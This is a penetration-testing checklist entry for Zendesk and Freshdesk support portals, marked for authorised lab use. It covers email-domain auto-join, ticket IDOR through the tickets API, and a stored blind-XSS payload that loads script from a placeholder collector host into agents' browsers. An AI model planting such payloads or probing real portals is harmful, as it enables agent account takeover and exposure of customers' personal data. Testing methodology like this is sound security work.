<!-- status: done -->
## WEB-TEC-19 · Zendesk / Freshdesk {#web-tec-19}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Found via** [recon fingerprint](#web-mth-04) · **Checks** 2

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

**Product focus.** Tech · support desks. Fingerprint: *.zendesk.com, *.freshdesk.com. Benign proof only.

#### 🟠 **P2** Email-domain / SSO join & ticket access
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** A support portal.

1. Check if signing up with the target's email domain auto-joins the agent/org (classic Zendesk misconfig).
2. Test ticket/IDOR access across users.
3. Confirm cross-user ticket read (your own test tickets first).

~~~~text
PAYLOAD: signup with user@target.com → agent access?   |   /api/v2/tickets/<id>
~~~~

**Confirm:** Domain-join grants agent access or ticket IDOR.  
**Escalate:** Internal ticket/PII exposure.

#### 🟠 **P2** Stored XSS / HTML in tickets
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** Ticket fields rendered to agents.

1. Plant a blind-XSS marker in a ticket subject/body/requester name.
2. Wait for an agent to render it.
3. Confirm via your collector.

~~~~text
PAYLOAD: ticket body: <script src=//YOUR-COLLECTOR></script>
~~~~

**Confirm:** Agent dashboard executes the payload.  
**Escalate:** Agent-side ATO.
